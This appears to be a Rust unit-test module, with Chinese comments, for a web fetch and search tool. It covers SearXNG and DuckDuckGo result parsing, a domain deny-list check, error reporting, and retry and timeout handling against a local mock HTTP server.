    #[test]
    fn t119_ac5_zero_results_is_error() {
        let (addr, _hits) = spawn_http(|_n, st| reply_json(st, "200 OK", r#"{"results":[]}"#));
        let e = web(
            &searxng_cfg(addr),
            &AllowAllGate,
            WebParams { query: "x".into() },
        )
        .expect_err("0 结果必报");
        assert_eq!(e.code, ToolErrorCode::NetFailed);
        assert!(
            e.message.message(crate::i18n::Lang::Zh).contains("无结果"),
            "{e}"
        );
    }

    /// #119 TC-AC6-1：响应非 JSON ⇒ 明确错误（不静默空）。
    #[test]
    fn t119_ac6_non_json_is_error() {
        let (addr, _hits) = spawn_http(|_n, st| reply_json(st, "200 OK", "<html>nope</html>"));
        let e = web(
            &searxng_cfg(addr),
            &AllowAllGate,
            WebParams { query: "x".into() },
        )
        .expect_err("非 JSON 必报");
        assert!(
            e.message.message(crate::i18n::Lang::Zh).contains("非 JSON"),
            "{e}"
        );
    }

    /// #119 TC-AC4-1：provider 5xx ⇒ NetFailed（不编造）。
    #[test]
    fn t119_ac4_provider_5xx_errors() {
        let (addr, _hits) = spawn_http(|_n, st| reply_json(st, "503 Service Unavailable", ""));
        let e = web(
            &searxng_cfg(addr),
            &AllowAllGate,
            WebParams { query: "x".into() },
        )
        .expect_err("5xx 必报");
        assert_eq!(e.code, ToolErrorCode::NetFailed);
    }

    /// #119 TC-AC6-2：DDG 选择器漂移 ⇒ 解析 0 条（由 `web` 昇为明确错误）。
    #[test]
    fn t119_ac6_ddg_drift_parses_zero() {
        let drifted = "<html><body><div class='totally-different'>x</div></body></html>";
        assert!(parse_ddg_results(drifted, 5).is_empty());
    }

    /// #119：searxng 缺 baseUrl ⇒ InvalidParams（fail-closed）。
    #[test]
    fn t119_searxng_requires_base_url() {
        let cfg = NetConfig {
            enabled: true,
            search: SearchConfig {
                provider: "searxng".into(),
                ..Default::default()
            },
            ..NetConfig::default()
        };
        let e =
            web(&cfg, &AllowAllGate, WebParams { query: "x".into() }).expect_err("缺 baseUrl 必拒");
        assert_eq!(e.code, ToolErrorCode::InvalidParams);
        assert!(
            e.message.message(crate::i18n::Lang::Zh).contains("baseUrl"),
            "{e}"
        );
    }

    /// #119：topN 上限钐制（解析层）。
    #[test]
    fn t119_top_n_clamped() {
        let many = r#"class="result__a""#.to_string()
            + &"<a class=\"result__a\" href=\"https://x.io/\">t</a>".repeat(20);
        assert_eq!(parse_ddg_results(&many, MAX_TOP_N).len(), MAX_TOP_N);
    }

    /// 测试用迷你 HTTP 服务器：**每连接独立线程**执行 behavior（阻塞型 behavior
    /// 不得拖住 accept 环——TC-C7-1 超时重试依赖并发 accept）。
    fn spawn_http(
        behavior: impl Fn(usize, &mut TcpStream) + Send + Sync + 'static,
    ) -> (SocketAddr, Arc<AtomicUsize>) {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
        let addr = listener.local_addr().expect("addr");
        let hits = Arc::new(AtomicUsize::new(0));
        let h2 = hits.clone();
        let bh = Arc::new(behavior);
        std::thread::spawn(move || {
            // ADR-085：`incoming()` 在 EMFILE 时产出 Err ⇒ 旧写法 `else { break }`
            // 会结束线程并丢弃 listener（客户端拿到 ECONNREFUSED）。改为有界重试。
            while let Some((mut st, _)) = accept_with_retry(|| listener.accept()) {
                let n = h2.fetch_add(1, AO::SeqCst);
                let bh2 = bh.clone();
                std::thread::spawn(move || bh2(n, &mut st));
            }
        });
        (addr, hits)
    }

    fn read_request(st: &mut TcpStream) {
        let mut buf = [0u8; 2048];
        let _ = st.read(&mut buf); // 吞掉请求头避免 RST
    }

    fn write_response(st: &mut TcpStream, status_line: &str, body: &[u8], extra: &str) {
        let head = format!(
            "{status_line}\r\nContent-Length: {}\r\nContent-Type: text/plain{extra}\r\n\r\n",
            body.len()
        );
        let _ = st.write_all(head.as_bytes());
        let _ = st.write_all(body);
        let _ = st.flush();
    }

    fn enabled_cfg(timeout: u64, cap: usize) -> NetConfig {
        NetConfig {
            enabled: true,
            timeout_secs: timeout,
            max_body_bytes: cap,
            ..NetConfig::default()
        }
    }

    /// TC-C7-1（#101 AC-7/F9）：传输失败重试环 + 状态/超限不重试 + 成功路径。
    /// T7 补盖：resolve_ddg_href（uddg 还原 + 非 DDG 原样透传）。
    #[test]
    fn ddg_href_restore_and_passthrough() {
        assert_eq!(
            resolve_ddg_href("//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Fa%20b&rut=x"),
            "https://example.com/a b"
        );
        assert_eq!(
            resolve_ddg_href("//duckduckgo.com/l/?rut=x&uddg=a%2Bb"),
            "a+b"
        );
        assert_eq!(
            resolve_ddg_href("https://direct.example.com/"),
            "https://direct.example.com/",
            "非跳转链接原样透传"
        );
    }

    /// T7 补盖：decode_entities（六实体全覆盖）。
    #[test]
    fn decode_entities_matrix() {
        assert_eq!(
            decode_entities("a&amp;b&lt;c&gt;d&quot;e&#x27;f&#39;g"),
            "a&b<c>d\"e'f'g"
        );
    }

    /// T7 补盖：denies（精确 + 子域 + 大小写归一 + 放行）。
    #[test]
    fn denies_matrix() {
        let cfg = NetConfig {
            enabled: true,
            require_approval: false,
            deny_domains: vec!["evil.com".into(), "banned.io".into()],
            timeout_secs: 5,
            max_body_bytes: 1024,
            max_retries: 1,
            search: SearchConfig::default(),
        };
        assert!(cfg.denies("evil.com"), "精确命中");
        assert!(cfg.denies("sub.evil.com"), "子域命中");
        assert!(cfg.denies("EVIL.COM"), "大小写归一");
        assert!(cfg.denies("x.BANNED.io"), "子域+大小写");
        assert!(!cfg.denies("evildomain.com"), "非子域不命中（前缀陷阱）");
        assert!(!cfg.denies("safe.com"), "放行");
    }

    /// #108-T8 波4：fetch 空校验 + host_of 空 host + ddg 畸形段 continue 臂矩阵。
    #[test]
    fn t8_fetch_and_parse_virgin_arms() {
        let gate = AllowAllGate;
        // fetch：url 空白（enabled 路径下的空参校验）。
        let e = fetch(
            &enabled_cfg(1, 1_000),
            &gate,
            FetchParams { url: "   ".into() },
        )
        .expect_err("空 url 拒");
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("url 不能为空"),
            "{}",
            e
        );
        // host_of：authority 缺失 ⇒「缺少 host」；authority 在但 host 段空 ⇒「host 为空」。
        let e = host_of("https:///x").expect_err("无 authority 拒");
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("缺少 host"),
            "{e:?}"
        );
        let e = host_of("https://:8080/x").expect_err("空 host 拒");
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("host 为空"),
            "{e:?}"
        );
        // parse_ddg_results：段=标记之间文本 ⇒ 畸形尾段逐一 continue（不 panic、不计入）。
        let m = r#"class="result__a""#;
        let malformed = format!(
            "prefix{m} seg-no-href {m} href=\"unterm-eof{m} href=\"a\" tail-no-gt-eof{m} href=\"a\">title-till-eof"
        );
        let rows = parse_ddg_results(&malformed, 5);
        assert!(rows.is_empty(), "畸形段全丢弃：{rows:?}");
        // 段语义注记：尾段无终结符会被后继锚点"补全"（算法链吸语义）——
        // 隔离判定须以"整页"为单位（此处 4 continue 臂已达测点）。
    }

    /// T7 补盖：parse_ddg_results 纯函数（混合跳转/直链/噪声段 + 5 条截断）。
    #[test]
    fn ddg_results_parse_fixture() {
        let html = r#"<div><a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fa.io%2Fx&amp;rut=1">A &amp; B</a></div>
<span>noise</span>
<a class="result__a" href="https://direct.io/">直链</a>
<a class="result__a" href="">空链丢弃</a>
"#;
        let rows = parse_ddg_results(html, 5);
        assert_eq!(rows.len(), 2, "噪声段与空链丢弃");
        assert_eq!(rows[0].title, "A & B");
        assert_eq!(rows[0].url, "https://a.io/x");
        assert_eq!(rows[1].title, "直链");
        assert_eq!(rows[1].url, "https://direct.io/");
        // 截断：>5 条只取 5。
        let many = r#"class="result__a""#.to_string()
            + &"<a class=\"result__a\" href=\"https://x.io/\">t</a>".repeat(7);
        assert_eq!(parse_ddg_results(&many, 5).len(), 5);
    }

    #[test]
    fn tc_c7_1_retry_and_degrade_matrix() {
        let gate = AllowAllGate;
        // a) 连接拒绝 ⇒ 重试 2 次后降级（端口 1 无监听，即时失败）。
        let e = fetch(
            &enabled_cfg(2, 1_000_000),
            &gate,
            FetchParams {
                url: "http://127.0.0.1:1/x".into(),
            },
        )
        .expect_err("必须降级");
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("重试 2 次"),
            "{}",
            e
        );
        // b) 404 ⇒ 状态异常即时降级、不重试（hits==1）。
        let (addr, hits) = spawn_http(|_n, st| {
            read_request(st);
            write_response(st, "HTTP/1.1 404 Not Found", b"nope", "");
        });
        let e2 = fetch(
            &enabled_cfg(3, 1_000_000),
            &gate,
            FetchParams {
                url: format!("http://{addr}/missing"),
            },
        )
        .expect_err("404 必须降级");
        assert!(
            e2.message
                .message(crate::i18n::Lang::Zh)
                .contains("HTTP 状态异常：404"),
            "{}",
            e2
        );
        assert_eq!(hits.load(AO::SeqCst), 1, "状态异常不得重试");
        // c) 永不响应 ⇒ 超时重试（hits==3 = 1 初次 + 2 重试）。
        let (addr3, hits3) = spawn_http(|_n, _st| {
            std::thread::sleep(std::time::Duration::from_secs(5));
        });
        let e3 = fetch(
            &enabled_cfg(1, 1_000_000),
            &gate,
            FetchParams {
                url: format!("http://{addr3}/slow"),
            },
        )
        .expect_err("超时必须降级");
        assert!(
            e3.message
                .message(crate::i18n::Lang::Zh)
                .contains("重试 2 次"),
            "{}",
            e3
        );
        assert_eq!(hits3.load(AO::SeqCst), 3, "超时应重试 2 次（1+2）");
        // d) 体超限 ⇒ 即时降级不重试（hits==1）。
        let big = vec![b'x'; 3_000_000];
        let (addr4, hits4) = spawn_http(move |n, st| {
            if n == 0 {
                read_request(st);
                write_response(st, "HTTP/1.1 200 OK", &big, "");
            }
        });
        let e4 = fetch(
            &enabled_cfg(5, 1_000_000),
            &gate,
            FetchParams {
                url: format!("http://{addr4}/big"),
            },
        )
        .expect_err("超限必须降级");
        assert!(
            e4.message.message(crate::i18n::Lang::Zh).contains("超上限"),
            "{}",
            e4
        );
        assert_eq!(hits4.load(AO::SeqCst), 1, "超限不得重试");
        // e) 200 成功路径。
        let (addr5, hits5) = spawn_http(|_n, st| {
            read_request(st);
            write_response(st, "HTTP/1.1 200 OK", b"hello-fetch", "");
        });
        let ok = fetch(
            &enabled_cfg(3, 1_000_000),
            &gate,
            FetchParams {
                url: format!("http://{addr5}/ok"),
            },
        )
        .expect("200 必须成功");
        assert!(ok.contains("hello-fetch"), "{ok}");
        assert_eq!(hits5.load(AO::SeqCst), 1);
    }

    /// TC-C1-3（#101 F14，真网 e2e——`cargo test -- --ignored tc_c1_3` 显式执行）。
    #[test]
    #[ignore = "真网门禁：需外网可达（沿用 #91 真云批模式）"]
    fn tc_c1_3_real_net_fetch() {
        let gate = AllowAllGate;
        let ok = fetch(
            &enabled_cfg(15, 1_000_000),
            &gate,
            FetchParams {
                url: "https://example.com".into(),
            },
        )
        .expect("真网 fetch");
        assert!(ok.contains("Example Domain"), "{ok}");
    }

    /// TC-C1-4（#101 F14，禁网负向——`-- --ignored tc_c1_4` 显式执行）：
    /// 不可路由地址 ⇒ 超时窗口内明确降级错误（不挂死）。
    #[test]
    #[ignore = "真网门禁：需网络栈（行为=明确错误非挂死）"]
    fn tc_c1_4_offline_negative() {
        let gate = AllowAllGate;
        let started = std::time::Instant::now();
        let e = fetch(
            &enabled_cfg(2, 1_000_000),
            &gate,
            FetchParams {
                url: "http://10.255.255.1:81/x".into(),
            },
        )
        .expect_err("不可路由必须降级");
        assert!(
            e.message.message(crate::i18n::Lang::Zh).contains("重试"),
            "{}",
            e
        );
        assert!(
            started.elapsed() < std::time::Duration::from_secs(15),
            "不得挂死"
        );
    }
}
